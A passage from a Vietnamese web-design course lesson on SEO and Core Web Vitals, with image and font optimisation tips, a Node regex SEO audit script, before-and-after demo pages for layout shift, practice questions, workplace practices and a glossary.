<li><strong>Đừng giấu ảnh chính trong CSS hay gán bằng JavaScript</strong>: trình duyệt chỉ bắt đầu tải sau khi mã đó chạy (chính là "độ trễ bắt đầu tải" ở phần 2).</li>
</ol>
<pre><code class="language-html">&lt;!-- ảnh chính: to, nằm trên màn hình đầu --&gt;
&lt;img src="/anh/hero.webp" alt="Ly cà phê muối nhìn từ trên xuống"
     width="1200" height="630" fetchpriority="high"&gt;

&lt;!-- ảnh thư viện: nằm xa phía dưới --&gt;
&lt;img src="/anh/gallery-1.webp" alt="Chỗ ngồi cạnh cửa sổ của quán"
     width="800" height="600" loading="lazy" decoding="async"&gt;</code></pre>
<p><code>decoding="async"</code>: cho phép trình duyệt giải mã ảnh không chặn việc vẽ các phần khác; chỉ là gợi ý tối ưu, không bắt buộc.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "đặt loading=lazy cho mọi ảnh cho nhanh".</strong> Lazy cho ảnh chính làm LCP <em>tệ hơn</em>, vì trình duyệt phải chờ bố cục xong mới quyết định ảnh có đang hiện hay không. Lazy dành cho ảnh khách chưa cuộn tới. Và lazy không sửa được CLS; <code>width</code>/<code>height</code> mới sửa được.</p></div>

<h3>10. Tối ưu phông chữ: chữ hiện nhanh và không nhảy</h3>
<p>Web font (phông chữ tải từ web) là một tệp trình duyệt phải tải trước khi vẽ chữ bằng nó. Trong lúc chờ, nó hoặc không hiện gì (chữ vô hình) hoặc hiện phông dự phòng rồi thay sau (có thể làm chữ xê dịch: một lần dịch bố cục).</p>
<ul>
<li>Dùng định dạng <strong>WOFF2</strong> (định dạng nén hiện đại) và giữ ít họ chữ, ít độ đậm.</li>
<li><code>font-display: swap</code> hiện chữ dự phòng ngay rồi thay khi phông về. Người đọc thấy chữ liền.</li>
<li>Preload (tải trước) đúng một phông dùng ở màn hình đầu, kèm <code>crossorigin</code> (bắt buộc với phông, kể cả từ chính site của bạn).</li>
<li>Dùng <strong>subset</strong> (bộ con) có chữ tiếng Việt. Phông thiếu glyph (hình dạng ký tự) tiếng Việt khiến trình duyệt vẽ chữ có dấu bằng phông dự phòng và chữ trông vỡ.</li>
<li>Chọn phông dự phòng có độ rộng gần giống để lúc thay chữ ít xê dịch; các mô tả CSS nâng cao như <code>size-adjust</code> có giúp, nhưng hãy xem bảng hỗ trợ trình duyệt trên MDN trước khi dựa vào.</li>
</ul>
<pre><code class="language-html">&lt;link rel="preload" href=&quot;/fonts/be-vietnam-pro-400.woff2" as="font" type="font/woff2" crossorigin&gt;
&lt;style&gt;
  @font-face {
    font-family: "Be Vietnam Pro";
    src: url("/fonts/be-vietnam-pro-400.woff2") format("woff2");
    font-weight: 400;
    font-display: swap;
  }
  body { font-family: "Be Vietnam Pro", system-ui, sans-serif; }
&lt;/style&gt;</code></pre>
<p>Một ý cuối về JavaScript: script nặng, nhất là của bên thứ ba (quảng cáo, khung chat, công cụ theo dõi), thường là lý do INP kém, vì chúng giữ luồng chính bận đúng lúc người dùng chạm. Hãy nạp script không thiết yếu bằng <code>defer</code> hoặc sau khi trang dùng được (xem <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">A.2</a>), và bỏ những gì không cần.</p>

<h3>Thêm một câu hỏi: web React (một trang, SPA) có gặp vấn đề SEO không?</h3>
<p>Googlebot chạy được JavaScript, nhưng làm ở bước sau, nên trang có nội dung chỉ xuất hiện sau khi JavaScript chạy sẽ được lập chỉ mục chậm và kém chắc chắn hơn. Bot xem trước link thường không chạy JavaScript chút nào. Vì vậy các site coi trọng SEO và thẻ chia sẻ dựng HTML trên máy chủ (SSR — server-side rendering) hoặc lúc build (SSG — static site generation): Next.js là lựa chọn phổ biến (<a href="/courses/nextjs">khoá Next.js</a>). Bạn sẽ gặp phía React ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">A.5</a> và ở <a href="/academy/courses/front-end-web-development-with-react">FER202</a>. Về tải lười trong React, xem <a href="/courses/react/learn?lessonSlug=rx-8-3-lazy">React 8.3</a>.</p>

<h3>Chạy thử từng bước: kiểm một trang xấu, sửa nó, rồi đo</h3>
<p>Tạo thư mục <code>seo-lab</code> trong VS Code. Bạn cần Node (đã cài ở các bài trước) và Chrome hoặc Edge.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Tạo trang xấu và nhìn nó</div><div class="lz-nsub">Lưu đoạn mã bên dưới thành <code>01-trang-xau.html</code> và lưu hình SVG cạnh nó thành <code>01-hero.svg</code>. Bấm đúp để mở. Tab ghi "Trang chủ" và nhìn không có gì sai. Đó chính là cái bẫy: <strong>SEO tệ thì mắt không thấy</strong>.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Để script tìm thứ mắt không thấy</div><div class="lz-nsub">Lưu <code>03-audit.mjs</code> (mã bên dưới) và chạy trên trang xấu. Nó in một dòng cho mỗi phép kiểm.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Sửa rồi chạy lại tới khi trang đạt</div><div class="lz-nsub">Lưu <code>02-trang-tot.html</code> và so hai tệp cạnh nhau trong VS Code (chuột phải → Select for Compare). Bản kiểm đi từ 1/12 lên 12/12.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Nhìn trong DevTools và trên web thật</div><div class="lz-nsub">Mở trang đã sửa, bấm F12, tab <strong>Elements</strong>: mở rộng <code>&lt;head&gt;</code> và tìm các thẻ của bạn. Rồi mở một web thật, chuột phải → "View page source" (đây là HTML thô mà bot thấy, khác với tab Elements vốn hiện trang sau khi JavaScript chạy). Bấm Ctrl+F / Cmd+F và tìm <code>og:title</code>. Thử cuongthai.com và một site bạn thích.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Chạy Lighthouse</div><div class="lz-nsub">Chạy máy chủ cho thư mục (tiện ích "Live Server" của VS Code, hoặc trong terminal gõ <code>npx serve .</code> rồi trả lời y). Mở trong cửa sổ ẩn danh, F12 → tab <strong>Lighthouse</strong> → chọn Mobile và các nhóm Performance, Accessibility, SEO → "Analyze page load". Bạn sẽ thấy các đồng hồ tròn và, ở mục SEO, danh sách phép kiểm đạt/không đạt. Làm cho cả trang xấu và trang đã sửa.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Nhìn một lần dịch bố cục xảy ra</div><div class="lz-nsub">Mở <code>09-cls-xau.html</code> qua máy chủ vừa chạy: sau 1,5 giây một banner bật lên và chữ nhảy xuống; sau 2,5 giây một tấm ảnh tải xong và đẩy đoạn cuối đi. Rồi mở <code>10-cls-tot.html</code>: cùng sự kiện, không gì dịch chuyển. Trong DevTools → Performance → bấm nút tải lại-ghi hình, nhìn hàng <strong>Layout Shifts</strong> (các thanh đỏ; bấm vào một thanh để xem điểm). Tuỳ chọn: menu ⋮ của DevTools → More tools → Rendering → tick "Layout Shift Regions" để thấy vùng xanh nhấp nháy ở chỗ bị dịch. Lưu ý: Lighthouse có thể không bắt được hai lần dịch ở giây 1,5 và 2,5 (nó có thể dừng ghi khi thấy trang đã tải xong). Nếu CLS hiện 0 hoặc rất nhỏ ở cả hai trang, hãy dùng bảng Performance → Layout Shifts và ghi hình khoảng 5 giây.</div></div></div>
</div>
<p>Bước 1: trang xấu, và hình SVG để trang tham chiếu.</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;title&gt;Trang chủ&lt;/title&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;h1&gt;Quán cà phê Gác Nhỏ&lt;/h1&gt;
  &lt;h1&gt;Thực đơn&lt;/h1&gt;
  &lt;h4&gt;Cà phê muối&lt;/h4&gt;
  &lt;img src="01-hero.svg"&gt;
  &lt;p&gt;Muốn xem thực đơn đầy đủ? &lt;a href=&quot;menu.html"&gt;Bấm vào đây&lt;/a&gt;&lt;/p&gt;
  &lt;img src="01-hero.svg" alt=""&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<pre><code class="language-html">&lt;svg xmlns="http://www.w3.org/2000/svg" width="1200" height="630" viewBox="0 0 1200 630"&gt;&lt;rect width="1200" height="630" fill="#c8a27a"/&gt;&lt;circle cx="600" cy="315" r="170" fill="#5b3a29"/&gt;&lt;circle cx="600" cy="315" r="120" fill="#e9d5bd"/&gt;&lt;/svg&gt;</code></pre>
<p>Bước 2: script kiểm. Chạy với hai trang làm tham số: <code>node 03-audit.mjs 01-trang-xau.html 02-trang-tot.html</code>.</p>
<pre><code class="language-javascript">// Kiểm SEO cơ bản bằng regex (đủ để học; công cụ thật dùng bộ phân tích HTML).
import fs from 'node:fs';

function audit(html) {
  const r = [];
  const ok = (pass, name, detail) =&gt; r.push({ pass, name, detail: detail || '' });
  const title = (html.match(/&lt;title&gt;([&#92;s&#92;S]*?)&lt;&#92;/title&gt;/i) || [])[1];
  ok(!!title, 'có &lt;title&gt;', title ? '"' + title.trim() + '" (' + title.trim().length + ' ký tự)' : 'thiếu');
  ok(/&lt;html[^&gt;]*&#92;blang="/i.test(html), '&lt;html lang&gt;');
  ok(/&lt;meta[^&gt;]*name="viewport"/i.test(html), 'meta viewport');
  ok(/&lt;meta[^&gt;]*name="description"[^&gt;]*content="[^"]+"/i.test(html), 'meta description');
  ok(/&lt;link[^&gt;]*rel="canonical"/i.test(html), 'link canonical');
  const levels = [...html.matchAll(/&lt;h([1-6])[&#92;s&gt;]/gi)].map((m) =&gt; Number(m[1]));
  const h1 = levels.filter((n) =&gt; n === 1).length;
  ok(h1 === 1, 'đúng 1 thẻ h1', 'có ' + h1);
  const skipped = levels.some((n, i) =&gt; i &gt; 0 &amp;&amp; n - levels[i - 1] &gt; 1);
  ok(!skipped, 'heading không nhảy cấp', 'thứ tự: h' + levels.join(' → h'));
  const imgs = html.match(/&lt;img&#92;b[^&gt;]*&gt;/gi) || [];
  const noAlt = imgs.filter((t) =&gt; !/&#92;balt=/i.test(t)).length;
  const emptyAlt = imgs.filter((t) =&gt; /&#92;balt=""/i.test(t)).length;
  ok(noAlt === 0, 'mọi &lt;img&gt; có thuộc tính alt', noAlt + '/' + imgs.length + ' ảnh không có alt');
  ok(emptyAlt === 0, 'không có alt rỗng', emptyAlt + ' ảnh alt="" (chỉ đúng nếu ảnh trang trí)');
  const noSize = imgs.filter((t) =&gt; !(/&#92;bwidth=/i.test(t) &amp;&amp; /&#92;bheight=/i.test(t))).length;
  ok(noSize === 0, 'mọi &lt;img&gt; có width + height', noSize + '/' + imgs.length + ' ảnh thiếu');
  const texts = [...html.matchAll(/&lt;a&#92;b[^&gt;]*&gt;([&#92;s&#92;S]*?)&lt;&#92;/a&gt;/gi)].map((m) =&gt; m[1].trim().toLowerCase());
  const bad = texts.filter((t) =&gt; ['bấm vào đây', 'click here', 'xem thêm', 'tại đây'].includes(t));
  ok(bad.length === 0, 'chữ liên kết có nghĩa', bad.length ? 'chữ xấu: "' + bad.join('", "') + '"' : '');
  const missingOg = ['og:title', 'og:type', 'og:image', 'og:url'].filter((p) =&gt; !html.includes('property="' + p + '"'));
  ok(missingOg.length === 0, 'Open Graph đủ 4 thẻ bắt buộc', missingOg.length ? 'thiếu: ' + missingOg.join(', ') : '');
  return r;
}

for (const file of process.argv.slice(2)) {
  const results = audit(fs.readFileSync(file, 'utf8'));
  console.log('== ' + file);
  for (const x of results) console.log((x.pass ? 'ĐẠT ' : 'LỖI ') + ' ' + x.name + (x.detail ? ' — ' + x.detail : ''));
  console.log('Tổng: ' + results.filter((x) =&gt; x.pass).length + '/' + results.length + ' đạt&#92;n');
}</code></pre>
<div class="out">== 01-trang-xau.html
ĐẠT  có &lt;title&gt; — "Trang chủ" (9 ký tự)
LỖI  &lt;html lang&gt;
LỖI  meta viewport
LỖI  meta description
LỖI  link canonical
LỖI  đúng 1 thẻ h1 — có 2
LỖI  heading không nhảy cấp — thứ tự: h1 → h1 → h4
LỖI  mọi &lt;img&gt; có thuộc tính alt — 1/2 ảnh không có alt
LỖI  không có alt rỗng — 1 ảnh alt="" (chỉ đúng nếu ảnh trang trí)
LỖI  mọi &lt;img&gt; có width + height — 2/2 ảnh thiếu
LỖI  chữ liên kết có nghĩa — chữ xấu: "bấm vào đây"
LỖI  Open Graph đủ 4 thẻ bắt buộc — thiếu: og:title, og:type, og:image, og:url
Tổng: 1/12 đạt

== 02-trang-tot.html
ĐẠT  có &lt;title&gt; — "Cà phê muối Gác Nhỏ — quán cà phê ở Thủ Đức" (43 ký tự)
ĐẠT  &lt;html lang&gt;
ĐẠT  meta viewport
ĐẠT  meta description
ĐẠT  link canonical
ĐẠT  đúng 1 thẻ h1 — có 1
ĐẠT  heading không nhảy cấp — thứ tự: h1 → h2 → h3
ĐẠT  mọi &lt;img&gt; có thuộc tính alt — 0/1 ảnh không có alt
ĐẠT  không có alt rỗng — 0 ảnh alt="" (chỉ đúng nếu ảnh trang trí)
ĐẠT  mọi &lt;img&gt; có width + height — 0/1 ảnh thiếu
ĐẠT  chữ liên kết có nghĩa
ĐẠT  Open Graph đủ 4 thẻ bắt buộc
Tổng: 12/12 đạt</div>
<p>Bước 3: trang đã sửa. So với trang xấu: <code>lang</code>, viewport, title và description mô tả đúng, canonical, bốn thẻ Open Graph, một h1 và heading đúng thứ tự, <code>alt</code> và kích thước cho ảnh, chữ liên kết có nghĩa.</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;
  &lt;title&gt;Cà phê muối Gác Nhỏ — quán cà phê ở Thủ Đức&lt;/title&gt;
  &lt;meta name="description" content="Gác Nhỏ bán cà phê muối, bạc xỉu và bánh nướng gần Đại học FPT TP.HCM. Mở cửa 7h–22h, có chỗ ngồi học nhóm."&gt;
  &lt;link rel="canonical" href=&quot;https://example.com/thuc-don/ca-phe-muoi"&gt;
  &lt;meta property="og:type" content="website"&gt;
  &lt;meta property="og:title" content="Cà phê muối Gác Nhỏ"&gt;
  &lt;meta property="og:description" content="Quán cà phê gần Đại học FPT TP.HCM, có chỗ học nhóm."&gt;
  &lt;meta property="og:image" content="https://example.com/anh/chia-se-1200x630.jpg"&gt;
  &lt;meta property="og:url" content="https://example.com/thuc-don/ca-phe-muoi"&gt;
  &lt;meta property="og:locale" content="vi_VN"&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;h1&gt;Cà phê muối Gác Nhỏ&lt;/h1&gt;
  &lt;h2&gt;Thực đơn&lt;/h2&gt;
  &lt;h3&gt;Cà phê muối&lt;/h3&gt;
  &lt;img src="01-hero.svg" alt="Ly cà phê muối nhìn từ trên xuống" width="1200" height="630"&gt;
  &lt;p&gt;Muốn biết thêm? Xem &lt;a href=&quot;menu.html"&gt;thực đơn đầy đủ của Gác Nhỏ&lt;/a&gt;.&lt;/p&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<p>Bước 6: hai trang CLS. Trang xấu chèn banner lên đầu và tải ảnh không chừa chỗ; trang tốt giữ một khe có chiều cao cố định và cho ảnh một cái hộp (<code>width</code>/<code>height</code> cộng <code>aspect-ratio</code>). Khe <code>#slot</code> đặt <code>min-height: 80px</code>, dư hơn chiều cao banner thật (khoảng 60 px: padding 18 × 2 cộng một dòng chữ có emoji), để banner không bao giờ cao hơn khe.</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;
  &lt;title&gt;CLS xấu — nội dung nhảy khi banner hiện&lt;/title&gt;
  &lt;style&gt;
    body { font-family: system-ui, sans-serif; max-width: 640px; margin: 0 auto; padding: 16px; }
    .banner { background: #ffe08a; padding: 18px; border-radius: 8px; }
    img { max-width: 100%; }
  &lt;/style&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;div id="slot"&gt;&lt;/div&gt;
  &lt;h1&gt;Bài viết về cà phê muối&lt;/h1&gt;
  &lt;p&gt;Đoạn này bạn đang đọc dở…&lt;/p&gt;
  &lt;img id="hero" alt="Ly cà phê muối"&gt;
  &lt;p&gt;Đoạn cuối bài. Nếu bạn định bấm một liên kết ở đây, nó sắp bị đẩy đi.&lt;/p&gt;
  &lt;script&gt;
    // Giả lập quảng cáo/banner tải chậm: 1,5 giây sau mới chèn lên ĐẦU trang
    setTimeout(() =&gt; {
      document.getElementById('slot').innerHTML = '&lt;div class="banner"&gt;🎉 Giảm 20% hôm nay!&lt;/div&gt;';
    }, 1500);
    // Giả lập ảnh tải chậm và KHÔNG khai báo kích thước
    setTimeout(() =&gt; { document.getElementById('hero').src = '01-hero.svg'; }, 2500);
  &lt;/script&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;
  &lt;title&gt;CLS tốt — chừa chỗ trước khi nội dung tới&lt;/title&gt;
  &lt;style&gt;
    body { font-family: system-ui, sans-serif; max-width: 640px; margin: 0 auto; padding: 16px; }
    #slot { min-height: 80px; }              /* chừa sẵn chỗ cho banner */
    .banner { background: #ffe08a; padding: 18px; border-radius: 8px; }
    img { display: block; width: 100%; height: auto; aspect-ratio: 1200 / 630; background: #eee; }  /* chừa sẵn hộp ảnh */
  &lt;/style&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;div id="slot"&gt;&lt;/div&gt;
  &lt;h1&gt;Bài viết về cà phê muối&lt;/h1&gt;
  &lt;p&gt;Đoạn này bạn đang đọc dở…&lt;/p&gt;
  &lt;img id="hero" alt="Ly cà phê muối" width="1200" height="630"&gt;
  &lt;p&gt;Đoạn cuối bài. Lần này liên kết ở đây đứng yên.&lt;/p&gt;
  &lt;script&gt;
    setTimeout(() =&gt; {
      document.getElementById('slot').innerHTML = '&lt;div class="banner"&gt;🎉 Giảm 20% hôm nay!&lt;/div&gt;';
    }, 1500);
    setTimeout(() =&gt; { document.getElementById('hero').src = '01-hero.svg'; }, 2500);
  &lt;/script&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<div class="callout ok">Bản kiểm bằng regex chỉ để học: công cụ thật (Lighthouse, validator) phân tích HTML đúng cách. Nhưng tự viết một bộ kiểm nhỏ là cách nhanh nhất để hiểu <em>cái gì</em> đang được kiểm.</div>

<h3>🎯 Đề thi hay hỏi</h3>
<p>SEO nằm ngoài giáo trình chính thức nên hiếm khi ra thi; thứ hay xuất hiện là phần nền trong bài (title, alt, heading, viewport). Dưới đây là câu luyện kiểu TE; không chép từ đề thật.</p>
<ol>
<li><strong>Phần tử nào đặt chữ hiện trên tab trình duyệt và làm dòng tiêu đề của kết quả tìm kiếm?</strong> Đáp án: <code>&lt;title&gt;</code> trong <code>&lt;head&gt;</code>. Phương án hấp dẫn mà sai là <code>&lt;h1&gt;</code>: nó hiện trong trang, không hiện trên tab.</li>
<li><strong>Thêm một ảnh đường kẻ thuần trang trí. <code>alt</code> đúng là gì?</strong> Đáp án: <code>alt=""</code> (có nhưng rỗng) để trình đọc màn hình bỏ qua. Sai: bỏ hẳn thuộc tính (trình đọc có thể đọc tên tệp) hoặc viết "ảnh đường kẻ".</li>
<li><strong>Cùng một bài viết vào được bằng <code>/ca-phe</code> và <code>/ca-phe?utm_source=fb</code>. Báo cho công cụ tìm kiếm URL chính bằng cách nào?</strong> Đáp án: <code>&lt;link rel="canonical" href="…/ca-phe"&gt;</code>. Sai: robots.txt (nó chỉ điều khiển việc tải, và sẽ chặn cả hai).</li>
<li><strong>Một trang đã nằm trong Google và cần biến mất. Cách nào đúng?</strong> Đáp án: thêm <code>&lt;meta name="robots" content="noindex"&gt;</code> và để trang vẫn tải được để bot thấy nó. Sai: chỉ <code>Disallow</code> trong robots.txt, vì nó không gỡ URL đã lập chỉ mục và còn khiến bot không thấy noindex.</li>
<li><strong>Lighthouse báo CLS cao do ảnh chính không có kích thước. Cách sửa tốt nhất?</strong> Đáp án: thêm <code>width</code> và <code>height</code> (hoặc <code>aspect-ratio</code> trong CSS) để chừa chỗ. Sai: <code>loading="lazy"</code> (không chừa chỗ, lại làm LCP tệ).</li>
<li><strong>Thiếu <code>&lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;</code> thì trang trên điện thoại thế nào?</strong> Đáp án: điện thoại dựng bố cục như màn hình desktop rộng (thường khoảng 980 px) rồi thu nhỏ cả trang, nên chữ bé xíu và phải zoom. Sai: "trang không hiện được" (vẫn hiện) hoặc "trang tự thành responsive" (ngược lại: bố cục desktop bị co lại).</li>
<li><strong><code>lang="vi"</code> trên thẻ <code>&lt;html&gt;</code> để làm gì?</strong> Đáp án: khai báo ngôn ngữ chính của trang để trình đọc màn hình đọc đúng giọng tiếng Việt và trình duyệt dịch trang đúng (không đề nghị dịch từ tiếng Việt). Sai: "tự dịch nội dung sang tiếng Việt" hoặc "đổi sang phông tiếng Việt": <code>lang</code> chỉ khai báo, không dịch và không đổi phông.</li>
</ol>
<p><strong>Dạng bài kiểu PE (luyện, không phải lời hứa đề sẽ ra):</strong> "Đây là trang có title rỗng, không có <code>lang</code>, ảnh thiếu <code>alt</code>, heading nhảy từ h1 sang h4. Sửa trong 15 phút." Làm theo thứ tự này sẽ phủ được hầu hết danh sách kiểm: lang → title → viewport → heading → alt → chữ liên kết → validate (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d6-1-on-te">ôn thi 6.1</a> có quy trình làm bài chung). Bạn cũng có thể luyện ở <a href="/exam?course=WED201c">Phòng thi</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — lẫn ba công cụ "chặn".</strong> <code>Disallow</code> trong robots.txt = "đừng tải". <code>noindex</code> = "đừng hiện trong tìm kiếm". Đăng nhập/phân quyền = "không ai được xem". Chỉ cái thứ ba mới thật sự bảo vệ. Đề thi và phỏng vấn rất thích bộ ba này.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li><strong>Phần head được sinh ra, không viết tay.</strong> Một component layout dựng title, description, canonical và thẻ og từ dữ liệu từng trang (trong Next.js là một hàm metadata chạy trên máy chủ). Người viết nội dung điền ô trong CMS (hệ quản trị nội dung); dev không dán thẻ bằng tay.</li>
<li><strong>Bản staging không được lập chỉ mục.</strong> Site thử nghiệm đặt mật khẩu (và thêm <code>noindex</code> qua header HTTP <code>X-Robots-Tag</code>: thẻ noindex gửi qua HTTP header, dùng được cho cả tệp không phải HTML như PDF), vì chỉ robots.txt thì không bảo vệ được. Danh sách phát hành kiểm rằng bản chính thức <em>không</em> mang những thứ đó.</li>
<li><strong>Sitemap được sinh lúc build</strong> từ cùng danh sách trang nên không lệch; nộp một lần ở Google Search Console, nơi sau đó còn báo lỗi lập chỉ mục và có báo cáo Core Web Vitals.</li>
<li><strong>Hiệu năng có ngân sách</strong> (ngân sách hiệu năng = giới hạn đặt trước, ví dụ ảnh chính không quá 200 KB hay LCP không quá 2,5 giây; vượt là báo đỏ)<strong>.</strong> Lighthouse chạy trong CI (kiểm tự động mỗi lần đẩy code) cho từng pull request (đề nghị gộp code để đồng đội duyệt) và báo đỏ nếu ví dụ ảnh chính quá nặng. Số liệu người dùng thật được thu bằng thư viện JavaScript nhỏ <code>web-vitals</code> của Google rồi gửi lên bảng theo dõi, vì số lab và số thực địa có thể lệch nhau.</li>
<li><strong>Đừng đuổi theo điểm 100.</strong> Sửa nguyên nhân lớn nhất trước (gần như luôn là: ảnh chính, script bên thứ ba, thiếu kích thước), đo lại, dừng khi người dùng thật đã nằm trong vùng "tốt".</li>
</ul>
<div class="note-ct">Ở một web thật như cuongthai.com, ảnh được phục vụ dạng WebP từ kho lưu trữ đối tượng, và trang do Next.js dựng. Khi kiểm một site của mình, hãy bắt đầu từ "View page source" và dữ liệu thực địa trong PageSpeed Insights: hai cách nhìn này không tốn gì mà trả lời được hầu hết câu hỏi.</div>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ul>
<li><strong>"Core Web Vitals là gì và bạn cải thiện LCP thế nào?"</strong> Trả lời ngắn: LCP = tải (phần tử lớn nhất được vẽ, tốt ≤ 2,5 giây), INP = độ nhạy (tốt ≤ 200 ms), CLS = ổn định thị giác (tốt ≤ 0,1). Với LCP tôi xét bốn phần: thời gian máy chủ, lúc ảnh chính bắt đầu tải, dung lượng tệp, và mã chặn render. Cách sửa thường gặp: nén và đổi cỡ ảnh, WebP/AVIF, <code>fetchpriority="high"</code>, không lazy cho ảnh chính, <code>defer</code> script.</li>
<li><strong>"robots.txt có bảo vệ /admin không?"</strong> Không. Nó là lời đề nghị công khai gửi bot lịch sự, thậm chí còn lộ đường dẫn. Bảo vệ bằng xác thực; dùng <code>noindex</code> để trang không hiện trong tìm kiếm.</li>
<li><strong>"Chúng tôi làm SPA bằng React và link chia sẻ Facebook hiện thẻ trống. Vì sao?"</strong> Bot chia sẻ đọc HTML đầu tiên, mà ở app dựng phía máy khách đó là cái vỏ rỗng. Cách sửa: dựng thẻ meta trên máy chủ (SSR/SSG, ví dụ Next.js), rồi tải lại trong Sharing Debugger. (Cách cũ là phục vụ riêng cho bot một bản dựng sẵn, gọi là dynamic rendering; Google không còn khuyến nghị, hãy ưu tiên SSR/SSG.)</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Tạo <code>seo-lab</code>. Lưu <code>01-trang-xau.html</code> và <code>03-audit.mjs</code>. Chạy <code>node 03-audit.mjs 01-trang-xau.html</code> và ghi lại phép kiểm nào lỗi.</li>
<li>Chép trang xấu thành <code>my-fix.html</code> và sửa tới khi bản kiểm in <code>Tổng: 12/12 đạt</code>. Đừng nhìn <code>02-trang-tot.html</code> trước.</li>
<li>Viết một <code>robots.txt</code> cho site có khu <code>/admin/</code> và trang tìm kiếm <code>/tim-kiem</code>, và một <code>sitemap.xml</code> 3 trang (dùng script ở mục 6). Nhớ thoát đúng trường hợp có <code>&amp;</code>.</li>
<li>Chạy máy chủ cho thư mục và chạy Lighthouse (Mobile, ẩn danh) trên <code>09-cls-xau.html</code> và <code>10-cls-tot.html</code>. Ghi lại CLS của từng trang (nếu Lighthouse cho cả hai trang gần 0, dùng bảng Layout Shifts ở bước 6 phần "Chạy thử").</li>
<li>Mở "View page source" ở trang chủ cuongthai.com và một site khác; tìm <code>&lt;title&gt;</code> và <code>og:image</code>. Ghi bạn thấy những thẻ nào.</li>
</ol>
<p><strong>Đạt khi:</strong> trang bạn sửa nhận <code>Tổng: 12/12 đạt</code> từ bản kiểm, và CLS bạn ghi cho trang "tot" ≈ 0 (≤ 0,1) và thấp hơn trang "xau" (trang tốt không có lần dịch đáng kể nào do banner hay ảnh).</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">SEO (tối ưu cho công cụ tìm kiếm)</span><span class="v">Làm cho trang dễ được công cụ tìm kiếm tìm thấy và hiểu.</span></div>
<div class="kv"><span class="k">Open Graph (og:) (giao thức đồ thị mở)</span><span class="v">Các thẻ meta mô tả thẻ chia sẻ (tiêu đề, ảnh, mô tả) cho Facebook, Zalo và ứng dụng tương tự.</span></div>
<div class="kv"><span class="k">canonical (URL chính)</span><span class="v">Liên kết báo cho công cụ tìm kiếm URL nào là bản chính trong các bản trùng.</span></div>
<div class="kv"><span class="k">robots.txt / sitemap.xml (tệp chỉ dẫn bot / bản đồ site)</span><span class="v">Tệp công khai đề nghị bot đừng tải gì / tệp liệt kê các URL bạn muốn được tìm thấy.</span></div>
<div class="kv"><span class="k">noindex (không lập chỉ mục)</span><span class="v">Chỉ thị đề nghị công cụ tìm kiếm không hiện trang trong kết quả.</span></div>
<div class="kv"><span class="k">LCP / INP / CLS</span><span class="v">Ba chỉ số của Core Web Vitals: tốc độ tải, độ nhạy phản hồi, độ ổn định thị giác.</span></div>
<div class="kv"><span class="k">Lab data / field data (dữ liệu giả lập / dữ liệu thực địa)</span><span class="v">Phép thử giả lập do bạn chạy (Lighthouse) so với số đo từ khách thật (CrUX).</span></div>
<div class="kv"><span class="k">Layout shift (dịch bố cục)</span><span class="v">Nội dung đang nhìn thấy bị xê dịch bất ngờ sau khi đã được vẽ.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Mỗi trang cần một <code>&lt;title&gt;</code> riêng, mô tả viết cho người đọc, <code>lang</code>, thẻ viewport, một h1 và heading đúng thứ tự; mô tả giúp người ta bấm, không giúp xếp hạng.</li>
<li>Dùng URL thân thiện, ổn định, không dấu; nhớ chữ "đ" không tự tách khi tạo slug.</li>
<li>Thẻ Open Graph (title, type, image, url) với ảnh tuyệt đối cỡ khoảng 1200×630 quyết định thẻ Facebook/Zalo; bot chủ yếu đọc HTML từ máy chủ, và mọi giá trị phải được thoát ký tự.</li>
<li>robots.txt là lời đề nghị công khai về việc tải trang, sitemap.xml là danh sách trang bạn muốn được tìm thấy; không cái nào bảo vệ hay đảm bảo gì; việc đó dành cho noindex và đăng nhập.</li>
<li>LCP (≤ 2,5 giây), INP (≤ 200 ms), CLS (≤ 0,1) được xét ở phân vị thứ 75 của lượt truy cập thật; Lighthouse là dữ liệu lab, CrUX là dữ liệu thực địa.</li>
